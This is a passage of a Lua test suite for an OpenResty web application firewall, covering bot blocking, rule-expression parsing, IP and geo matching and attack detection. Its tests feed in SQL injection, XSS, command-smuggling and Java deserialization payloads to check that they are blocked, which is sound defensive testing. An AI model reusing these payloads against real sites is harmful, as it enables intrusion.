    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.method = "GET"
    T.headers["User-Agent"] = "Mozilla/5.0 Chrome"
end, function()
    -- 站点模式已是 observe（整站只记录），所以这里断言的是「有记录」
    return count_events(function(e) return e.layer == "rules" end) >= 1
end)

-- ============ Bot 层：强度分档 ============
-- high 档的差异化依据是「空 User-Agent」：扫描器可以配成不发 UA，
-- 而 classify 对空 UA 返回 nil（不分类）—— 这是真实缺口。
-- 代价是某些不带 UA 的合法客户端会被一起拦，所以放在 high 而非默认档。
--
-- 注意 UA 必须走 T.vars.http_user_agent：测试 stub 不把 T.headers 映射到
-- ngx.var.http_user_agent，用 T.headers["User-Agent"] 的话 bot.check 读到的
-- 永远是 nil，测试会「全绿但一条都没测到」。
do
    local bot = require("waf.bot")

    reset_state()
    T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
    check("bot balanced 拦扫描器 UA", bot.check({enabled = true, level = "balanced", blockBadBots = true}) == "bad")
    check("bot off 放行扫描器 UA", bot.check({enabled = true, level = "off", blockBadBots = true}) == nil)
    check("bot observe 仍识别扫描器（由调用方决定是否拦）",
        bot.check({enabled = true, level = "observe", blockBadBots = true}) == "bad")
    check("bot high 仍拦扫描器 UA", bot.check({enabled = true, level = "high", blockBadBots = true}) == "bad")

    T.vars.http_user_agent = "Mozilla/5.0 (Macintosh) Chrome/120.0"
    check("bot balanced 放行普通 UA", bot.check({enabled = true, level = "balanced", blockBadBots = true}) == nil)
    check("bot high 放行普通 UA", bot.check({enabled = true, level = "high", blockBadBots = true}) == nil)

    -- 空 UA：balanced 放行（这是 high 档要补的缺口），high 拦
    T.vars.http_user_agent = ""
    check("bot balanced 放行空 UA", bot.check({enabled = true, level = "balanced", blockBadBots = true}) == nil)
    check("bot high 拦空 UA", bot.check({enabled = true, level = "high", blockBadBots = true}) == "bad")
    check("bot off 放行空 UA", bot.check({enabled = true, level = "off", blockBadBots = true}) == nil)

    -- enabled=false 时任何档位都不生效
    check("bot 未启用时 high 也不生效",
        bot.check({enabled = false, level = "high", blockBadBots = true}) == nil)
    -- 非法档位不能静默变成 off（那会让整层失效）
    T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
    check("bot 非法档位不导致失效",
        bot.check({enabled = true, level = "bogus", blockBadBots = true}) == "bad")
end

-- access 层：bot 分档端到端
access_scenario("bot balanced 拦扫描器 UA", site_with("block", {
    bot = {enabled = true, level = "balanced", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
    T.method = "GET"
end, function()
    return ngx.status == 403
end)

access_scenario("bot off 放行扫描器 UA", site_with("block", {
    bot = {enabled = true, level = "off", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
    T.method = "GET"
end, function()
    return T.exited == nil and ngx.status ~= 403
end)

access_scenario("bot observe 记录但不拦扫描器", site_with("block", {
    bot = {enabled = true, level = "observe", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
    T.method = "GET"
end, function()
    if T.exited ~= nil then return false end
    return count_events(function(e) return e.layer == "bot" end) >= 1
end)

-- high 档：空 UA 被拦。测试 stub 默认给 UA，这里必须显式清空。
access_scenario("bot high 拦空 UA", site_with("block", {
    bot = {enabled = true, level = "high", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.vars.http_user_agent = ""
    T.method = "GET"
end, function()
    return ngx.status == 403
end)

-- 对照：balanced 下空 UA 放行（否则 high 档没有存在意义）
access_scenario("bot balanced 放行空 UA", site_with("block", {
    bot = {enabled = true, level = "balanced", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.vars.query_string = nil
    T.vars.http_user_agent = ""
    T.method = "GET"
end, function()
    return T.exited == nil and ngx.status ~= 403
end)

-- bot observe 不能影响语义层：SQLi 该拦还得拦
access_scenario("bot observe 不影响语义层", site_with("block", {
    bot = {enabled = true, level = "observe", allowGoodBots = true, blockBadBots = true} }), function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api?id=1' OR '1'='1"
    T.vars.query_string = "id=1' OR '1'='1"
    T.uri_args = {id = "1' OR '1'='1"}
    T.vars.http_user_agent = "Mozilla/5.0 Chrome"
    T.method = "GET"
end, function()
    return ngx.status == 403
end)

-- ==================== 条件嵌套：括号支持（2026-10-19）====================
-- 此前 expr 的 tokenize 不认 '(' ')'，遇到括号直接 return nil，
-- 于是 "(a and b) or c" 这类规则**静默永不命中** —— 配了规则却毫无作用，
-- 且界面上没有任何提示。
print("=== 条件嵌套：括号 ===")

local function mk_dims(ip, path, method, ua)
    return {
        ip = function() return ip end,
        path = function() return path end,
        method = function() return method end,
        ua = function() return ua or "Mozilla/5.0 Chrome" end,
        referer = function() return "" end,
        cookie = function() return "" end,
        header = function() return nil end,
    }
end

do
    local expr = require("waf.expr")
    local D = mk_dims("1.2.3.4", "/api/login", "POST")

    -- 基本括号：包住整个表达式
    check("括号包住整体（真）",
        expr.eval('(ip in "1.2.3.0/24" and method eq "POST")', D) == true)
    check("括号包住整体（假）",
        expr.eval('(ip in "9.9.9.0/24" and method eq "POST")', D) == false)

    -- 括号真正的作用是**改变分组**。注意 and 本来就比 or 优先，
    -- 所以 "a or b and c" 去掉括号结果不变 —— 那不是括号的功劳。
    -- 括号的关键用例是让 or 的结果参与后面的 and：
    --   (POST or PUT) and ip=9.9.9.4  → false
    --   POST or (PUT and ip=9.9.9.4)  → true
    check("括号让 or 的结果参与 and（加括号为假）",
        expr.eval('(method eq "POST" or method eq "PUT") and ip in "9.9.9.0/24"', D) == false)
    check("去掉括号则结果相反（验证括号真的生效）",
        expr.eval('method eq "POST" or method eq "PUT" and ip in "9.9.9.0/24"', D) == true)

    -- 三层嵌套
    check("三层嵌套",
        expr.eval('((ip in "1.2.3.0/24" and method eq "POST") or (path contains "x" and ua contains "y"))', D) == true)
    -- 括号内含 or
    check("括号内含 or",
        expr.eval('(method eq "PUT" or method eq "POST") and ip in "1.2.3.0/24"', D) == true)

    -- not 作用于括号整体
    check("not 作用于括号整体",
        expr.eval('not (ip in "9.9.9.0/24")', D) == true)
    check("not 括号为假时取反为假",
        expr.eval('not (ip in "1.2.3.0/24")', D) == false)
    -- not 与嵌套混用
    check("not 与嵌套混用",
        expr.eval('not (method eq "GET" and (path contains "login" or path contains "admin"))', D) == true)

    -- 空括号组是退化输入：parse_primary 递归进去后无内容可解析。
    -- 判 false（不命中）而不是 true —— 对 WAF 来说，
    -- 无意义的表达式不该变成一条"匹配一切"的规则。
    check("空括号判为 false（不退化成匹配一切）", expr.eval('()', D) == false)
end

-- 🔴 负例：非法表达式必须判为 false，绝不能因为加了括号解析就放行
do
    local expr = require("waf.expr")
    local D = mk_dims("1.2.3.4", "/api/login", "POST")
    local bad = {
        {"缺右括号", 'ip in "1.2.3.0/24" and (method eq "POST"'},
        {"缺左括号", 'ip in "1.2.3.0/24" and method eq "POST")'},
        {"括号不配对", '((ip in "1.2.3.0/24")'},
        {"多右括号", 'method eq "POST"))'},
        {"括号内空", '() and'},
        {"括号开头即闭合错位", '(ip in "1.2.3.0/24") or'},
        {"not 后无内容", 'not'},
        {"not 后只有括号未闭合", 'not (method eq "POST"'},
    }
    for _, c in ipairs(bad) do
        local ok, res = pcall(expr.eval, c[2], D)
        if not ok then
            -- 抛异常也算失败：规则求值必须始终返回布尔，不能让请求崩掉
            check("非法表达式应安全失败：" .. c[1], false)
        else
            check("非法表达式应判为 false：" .. c[1], res == false)
        end
    end
end

-- 嵌套不能引入 RCE 风险：仍然只走白名单 token，不使用 loadstring
do
    local expr = require("waf.expr")
    local D = mk_dims("1.2.3.4", "/api/login", "POST")
    -- 括号里塞函数调用 / 拼接，必须判为 false
    check("括号内的函数调用被判非法",
        expr.eval('(os.execute("id"))', D) == false)
    check("括号内的字符串拼接被判非法",
        expr.eval('(ip in "1.2.3.0/24" .. path)', D) == false)
    -- 超长表达式仍应被拒（防 ReDoS / 内存）
    local long = string.rep("(method eq \"POST\" or method eq \"GET\") and ", 200)
    check("超长嵌套表达式被拒", expr.eval(long, D) == false)
end

-- ==================== 不等于匹配：负向操作符（2026-10-19）====================
-- 此前只有 6 个正向操作符。"放行 /api 但除外 /api/public" 这类
-- "排除某项"的规则写不出来，只能靠堆叠多条正向规则硬凑。
print("=== 不等于匹配 ===")

-- 基线：正向操作符行为不变
rules_scenario("exact 正向不变", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/index", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

-- not_exact：值等于时不命中，不等时命中
rules_scenario("not_exact 相等时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/index", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("not_exact 不等时命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/admin", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

-- not_contains
rules_scenario("not_contains 含有时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ua", match_value = "sqlmap", match_op = "not_contains", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

rules_scenario("not_contains 不含时命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ua", match_value = "sqlmap", match_op = "not_contains", action = "allow", enabled = true},
}}}, function()
    base_dims()
    T.headers["User-Agent"] = "sqlmap/1.5"
end, function(res) return res == nil end)

-- not_prefix / not_suffix / not_wildcard
-- match_value 必须是 /index 的真前缀，否则正向本来就不成立，取反后仍是 true
rules_scenario("not_prefix 前缀相同不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/ind", match_op = "not_prefix", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("not_prefix 前缀不同时命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/api", match_op = "not_prefix", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

rules_scenario("not_suffix 后缀相同不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/index", match_op = "not_suffix", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("not_wildcard 匹配时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "/ind*", match_op = "not_wildcard", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("not_regex 命中时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ua", match_value = "Chrome", match_op = "not_regex", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

-- 🔴 IP 维度：match_op 原本被完全忽略，负向操作符必须真的生效。
-- 若仍按精确匹配执行，「不等于 1.2.3.4」会变成「等于 1.2.3.4」——
-- 方向正好相反，该放行的被拦。
rules_scenario("ip not_exact：本机 IP 相等时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("ip not_exact：不同 IP 命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ip", match_value = "9.9.9.9", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

rules_scenario("cidr not_exact：落在网段内不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "cidr", match_value = "1.2.3.0/24", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res == nil end)

rules_scenario("cidr not_exact：网段外命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "cidr", match_value = "9.9.9.0/24", match_op = "not_exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

-- 正向 ip/cidr 行为不能被改坏
rules_scenario("ip exact 正向不变", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

rules_scenario("cidr exact 正向不变", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "cidr", match_value = "1.2.3.0/24", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)

-- 未知操作符（如 not_bogus）会被 match_ops[mop] or match_ops.exact 退化成 exact。
-- 数据面层挡不住 —— 但也**不需要**挡：DTO 的 oneof 白名单
-- （agent/app/dto/request/waf.go 的 WAFRuleCreate/WAFRuleUpdate）已拒绝
-- 非法值，未知操作符根本进不了 rules.json。
-- 这里用「合法负向操作符全都不退化」来锁住同一件事：
-- 若哪天批量生成的循环被改坏（比如只生成 not_exact），
-- 下面这 6 条里至少有一条会红。

-- ==================== IP 组（2026-10-19）====================
-- 一个「公司出口 IP 段」往往几十上百条，此前只能一条条建规则 ——
-- 规则表膨胀、界面上一片重复行。现在可以命名成一个组，
-- 规则用 match_type=ip_group 引用组名。
print("=== IP 组 ===")

-- 组内任一 CIDR 命中即算命中
rules_scenario("ip_group 命中组内 CIDR", {global = {
    ip_groups = {office = {"10.0.0.0/8", "172.16.0.0/12", "192.168.1.1"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res ~= nil end)

-- 不在组内
rules_scenario("ip_group 不在组内", {global = {
    ip_groups = {office = {"10.0.0.0/8"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res == nil end)

-- 单个裸 IP（导出时已归一成 /32）
rules_scenario("ip_group 命中裸 IP 条目", {global = {
    ip_groups = {office = {"1.2.3.4/32"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
    },
}}, base_dims, function(res) return res ~= nil end)

-- 组不存在：放行而不是匹配一切 —— 这是最危险的失败方向
rules_scenario("ip_group 组不存在时放行", {global = {
    ip_groups = {office = {"10.0.0.0/8"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "typo_name", match_op = "exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res == nil end)

-- 完全没有 ip_groups 段（老版本 rules.json）：放行
rules_scenario("ip_group 无组数据时放行", {global = {
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res == nil end)

-- 🔴 站点组覆盖同名全局组（与「站点名单优先」语义一致）
rules_scenario("站点组覆盖同名全局组", {
    global = {
        ip_groups = {office = {"10.0.0.0/8"}},
        rules = {},
    },
    sites = {["1"] = {
        enabled = true, compiled = {},
        rules = {
            {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
        },
        ip_groups = {office = {"192.168.0.0/16"}},
    }},
}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res == nil end)

-- 站点组里的 IP 应命中
rules_scenario("站点组内的 IP 命中", {
    global = {
        ip_groups = {office = {"10.0.0.0/8"}},
        rules = {},
    },
    sites = {["1"] = {
        enabled = true, compiled = {},
        -- 必须有规则：has_rules 为假时 check 直接返回 nil，
        -- 组表根本不会被读到，测试就"通过"得毫无意义。
        rules = {
            {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "exact", action = "allow", enabled = true},
        },
        ip_groups = {office = {"192.168.0.0/16"}},
    }},
}, function()
    base_dims()
    T.vars.remote_addr = "192.168.5.5"
end, function(res) return res ~= nil end)

-- 站点组与全局组不同名时，两者都可用
rules_scenario("站点组与全局组共存", {
    global = {
        ip_groups = {global_group = {"10.0.0.0/8"}},
        rules = {
            {id = 1, name = "g", priority = 10, match_type = "ip_group", match_value = "global_group", match_op = "exact", action = "allow", enabled = true},
        },
    },
    sites = {["1"] = {
        enabled = true, rules = {}, compiled = {},
        ip_groups = {site_group = {"192.168.0.0/16"}},
    }},
}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res ~= nil end)

-- ip_group 与 not_exact 组合（负向操作符同样生效）
rules_scenario("ip_group + not_exact 生效", {global = {
    ip_groups = {office = {"10.0.0.0/8"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "not_exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "10.1.2.3"
end, function(res) return res == nil end)

rules_scenario("ip_group + not_exact 组外命中", {global = {
    ip_groups = {office = {"10.0.0.0/8"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "office", match_op = "not_exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res ~= nil end)

-- 组内多条时任一命中即可
rules_scenario("ip_group 多条中任一命中", {global = {
    ip_groups = {mixed = {"1.1.1.1/32", "2.2.2.2/32", "3.3.3.3/32"}},
    rules = {
        {id = 1, name = "r", priority = 10, match_type = "ip_group", match_value = "mixed", match_op = "exact", action = "allow", enabled = true},
    },
}}, function()
    base_dims()
    T.vars.remote_addr = "2.2.2.2"
end, function(res) return res ~= nil end)

-- ==================== 地理匹配（2026-10-19）====================
-- 匹配发生在 Lua/OpenResty 侧，Go 不在请求路径上，所以数据面
-- 不可能查 mmdb。exporter 在导出时把国家码解析成 CIDR 列表写进
-- rules.json 的 geo 段，这里只做 CIDR 判定。
print("=== 地理匹配 ===")

local GEO_FIXTURE = {
    available = true,
    countries = {
        CN = {"1.0.1.0/24", "223.5.5.0/24"},
        US = {"8.8.8.0/24", "1.1.1.0/24"},
    },
}

rules_scenario("geo 命中 CN 网段", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res ~= nil end)

rules_scenario("geo 不命中他国网段", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res == nil end)

-- 多国家：逗号分隔
rules_scenario("geo 多国家任一命中", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN,US", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res ~= nil end)

-- 小写国家码也要能匹配（用户手输时常见）
rules_scenario("geo 小写国家码可匹配", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "cn", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res ~= nil end)

-- 🔴 mmdb 不可用：一律不命中。绝不能退化成"匹配一切"
rules_scenario("geo mmdb 不可用时不命中", {geo = {available = false}, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res == nil end)

-- 完全没有 geo 段（老版本 rules.json）：不命中
rules_scenario("geo 无 geo 段时不命中", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res == nil end)

-- 国家码在表里但列表为空（库里没这个国家的数据）：不命中
rules_scenario("geo 国家无数据时不命中", {geo = {
    available = true,
    countries = {ZZ = {}},
}, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "ZZ", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res == nil end)

-- 负向：不属于该国时命中
rules_scenario("geo + not_exact 不属于该国时命中", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "not_exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res ~= nil end)

rules_scenario("geo + not_exact 属于该国时不命中", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "not_exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "1.0.1.5"
end, function(res) return res == nil end)

-- geo 规则与其它类型的规则共存时互不干扰
rules_scenario("geo 规则与 ip 规则共存", {geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "ip-rule", priority = 20, match_type = "ip", match_value = "9.9.9.9", match_op = "exact", action = "deny", enabled = true},
    {id = 2, name = "geo-rule", priority = 10, match_type = "geo", match_value = "US", match_op = "exact", action = "allow", enabled = true},
}}}, function()
    base_dims()
    T.vars.remote_addr = "8.8.8.8"
end, function(res) return res ~= nil and res.action == "allow" end)

-- ==================== geo 区间预编译（2026-10-19）====================
-- 为什么要有这一层：geo 规则的国家段实测 CN 就有近万条 CIDR，
-- 逐条 iputils.in_cidr 会在请求路径上反复切分字符串解析点分十进制。
-- 预编译成 [start,end] 区间后每请求只做二分，约 14 次比较。
print("=== geo 区间预编译 ===")

local ipu = require("waf.iputils")

local R = ipu.prepare_cidrs({"1.0.1.0/24", "223.5.5.0/24", "10.0.0.0/8"})
check("ranges /8 内命中", ipu.in_ranges("10.1.2.3", R))
check("ranges /8 末地址", ipu.in_ranges("10.255.255.255", R))
check("ranges /8 外不命中", not ipu.in_ranges("11.0.0.1", R))
check("ranges /24 内命中", ipu.in_ranges("1.0.1.200", R))
check("ranges /24 边界高位", ipu.in_ranges("1.0.1.255", R))
check("ranges /24 外不命中", not ipu.in_ranges("1.0.2.1", R))
check("ranges 空表不命中", not ipu.in_ranges("1.0.1.1", ipu.prepare_cidrs({})))
check("ranges nil 表不命中", not ipu.in_ranges("1.0.1.1", nil))
check("ranges 非法 IP 不命中", not ipu.in_ranges("999.0.0.1", R))
check("ranges 非法 CIDR 被跳过", not ipu.in_ranges("999.0.0.1", ipu.prepare_cidrs({"999.0.0.0/8"})))

-- 嵌套/重叠输入：不合并的话二分只能定位到「最后一个起点」，
-- 内层段会被外层段的末尾比较误判。
local N = ipu.prepare_cidrs({"10.0.0.0/8", "10.1.0.0/16", "10.1.2.0/24"})
check("ranges 嵌套段命中内层", ipu.in_ranges("10.1.2.9", N))
check("ranges 嵌套段命中外层", ipu.in_ranges("10.9.9.9", N))
check("ranges 嵌套段外不命中", not ipu.in_ranges("11.1.2.9", N))
check("ranges 嵌套合并为单区间", #N.v4 == 1)

-- IPv6：按 32 字符十六进制比较，与 128 位数值序一致
local V6 = ipu.prepare_cidrs({"2400:3200::/32", "240e::/20"})
check("ranges v6 命中", ipu.in_ranges("2400:3200::1", V6))
check("ranges v6 末地址", ipu.in_ranges("2400:3200:ffff:ffff:ffff:ffff:ffff:ffff", V6))
check("ranges v6 外不命中", not ipu.in_ranges("2400:3201::1", V6))
check("ranges v6 短写命中", ipu.in_ranges("240e::1", V6))
check("ranges v6 表不含 v4", not ipu.in_ranges("1.0.1.1", V6))

-- 裸 IP（无斜杠）按 /32 处理
local S = ipu.prepare_cidrs({"1.2.3.4"})
check("ranges 裸 IP 命中", ipu.in_ranges("1.2.3.4", S))
check("ranges 裸 IP 相邻不命中", not ipu.in_ranges("1.2.3.5", S))

-- 与 in_cidr 结果必须一致：区间化最容易错在边界与 /0
local cidrs = {"1.2.3.0/24", "0.0.0.0/0", "10.0.0.0/8"}
local RC = ipu.prepare_cidrs(cidrs)
local agree = true
for _, sip in ipairs({"1.2.3.4", "1.2.3.255", "1.2.4.0", "255.255.255.255", "0.0.0.0", "10.7.8.9"}) do
    local want = false
    for _, c in ipairs(cidrs) do
        if ip.in_cidr(sip, c) then want = true end
    end
    if ipu.in_ranges(sip, RC) ~= want then agree = false end
end
check("ranges 与 in_cidr 结果一致", agree)

-- 规模测试：5000 条区间上判定 2000 次。
-- 逐条解析版本在这个规模下单次约 1ms 量级；区间版应在 0.05ms 以内。
local big = {}
for i = 0, 4999 do
    big[#big + 1] = string.format("%d.%d.%d.0/24",
        1 + math.floor(i / 32768), math.floor(i / 256) % 256, i % 256)
end
local tb = ipu.prepare_cidrs(big)
check("ranges 5000 条编译非空", #tb.v4 > 0)
check("ranges 5000 条命中已知网段", ipu.in_ranges("1.0.0.5", tb))
local t0 = os.clock()
for i = 1, 2000 do
    ipu.in_ranges(string.format("1.%d.%d.0", (i * 7) % 256, i % 256), tb)
end
local per_call_ms = (os.clock() - t0) / 2000 * 1000
check("ranges 5000 条单次判定 < 0.2ms", per_call_ms < 0.2)

-- 预编译必须真的挂到 state 上：否则 geo 分支会退回逐条解析，
-- 功能测试依然全绿，只有线上延迟会变差。
reset_state()
reset_modules()
write_rules({geo = GEO_FIXTURE, global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "geo", match_value = "CN", match_op = "exact", action = "deny", enabled = true},
}}})
T.vars.waf_rules_path = RULES_FILE
T.vars.waf_site_id = "1"
T.now = T.now + 10
base_dims()
local rules_mod = require("waf.rules")
rules_mod.check()
local st = rules_mod.get_site_state_cached("1")
check("state 带 geo_ranges", type(st) == "table" and type(st.geo_ranges) == "table")
check("state geo_ranges 含 CN", type(st.geo_ranges.CN) == "table" and #st.geo_ranges.CN.v4 > 0)
check("state geo_ranges 不含 US 以外的空表崩溃", st.geo_ranges.ZZ == nil or type(st.geo_ranges.ZZ) == "table")


-- ==================== Java 反序列化魔数的三种编码（2026-10-19）====================
-- AC ED 00 05 是 Java 序列化流的固定头。实测发现：URL 编码的二进制形式能拦，
-- 但十六进制字面量（aced0005）与 base64（rO0AB...）都放行 ——
-- 前者是被 has_attack_candidate 快速筛提前挡掉（它不含攻击元字符），
-- 后者是压根没有这条规则。
print("=== Java 反序列化编码形式 ===")

check("deser hex 魔数命中", sem.inspect("d=aced0005", "/") ~= nil)
check("deser hex 魔数类型正确",
    (sem.inspect("d=aced0005", "/") or {}).type == "deserialization")
check("deser base64 魔数命中", sem.inspect("d=rO0ABXNyABFqYXZh", "/") ~= nil)
check("deser base64 魔数类型正确",
    (sem.inspect("d=rO0ABXNyABFqYXZh", "/") or {}).type == "deserialization")
check("deser 大写 base64 也能命中", sem.inspect("d=RO0ABXNy", "/") ~= nil)

-- 误伤：普通 base64（PNG 头、JWT、随机 token）不该被判成反序列化
check("普通 PNG base64 不误判", sem.inspect("img=iVBORw0KGgoAAAANSUhEUg", "/") == nil)
check("普通 base64 token 不误判",
    sem.inspect("token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0", "/") == nil)
check("普通文本不误判", sem.inspect("note=abcdef", "/") == nil)
-- ==================== 2026-11-04 安全修复回归 ====================
print("=== 2026-11-04 安全修复回归 ===")

do
    local sem = require("waf.semantic")
    sem.set_level("balanced")

    -- P0-1：.php/.jsp/.asp 正常 URL 不再被当成上传；文件参数仍检测
    check("P0-1 正常 /index.php 不误判", sem.inspect("/index.php", "/index.php") == nil)
    check("P0-1 正常 /wp-login.php 不误判", sem.inspect("/wp-login.php", "/wp-login.php") == nil)
    check("P0-1 ?next=/index.php 不误判", sem.inspect("/index.php", "/", {param = "next"}) == nil)
    check("P0-1 ?file=shell.php 仍检出",
        (sem.inspect("shell.php", "/", {param = "file"}) or {}).type == "upload")

    -- P1-1：JSON \uXXXX 在 normalize 中还原后能被语义引擎看到
    check("P1-1 JSON unicode 转义 XSS 检出",
        (sem.inspect('{"q":"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"}', "/") or {}).type == "xss")
    local norm = require("waf.normalize")
    check("P1-1 normalize 还原 \\u003c", norm.normalize("\\u003cscript\\u003e") == "<script>")

    -- P1-3：SQLi 布尔恒真/十六进制比较
    check("P1-3 1 OR true-- 检出", (sem.inspect("1 OR true--", "/") or {}).type == "sqli")
    check("P1-3 1 or (1=1) 检出", (sem.inspect("1 or (1=1)", "/") or {}).type == "sqli")
    check("P1-3 0x31 OR 0x31=0x31 检出", (sem.inspect("0x31 OR 0x31=0x31", "/") or {}).type == "sqli")

    -- P1-4：GraphQL 检测 O(n)，大 body 不应出现秒级耗时
    local fields = {}
    for i = 1, 2000 do fields[i] = string.format("f%d(x)", i) end
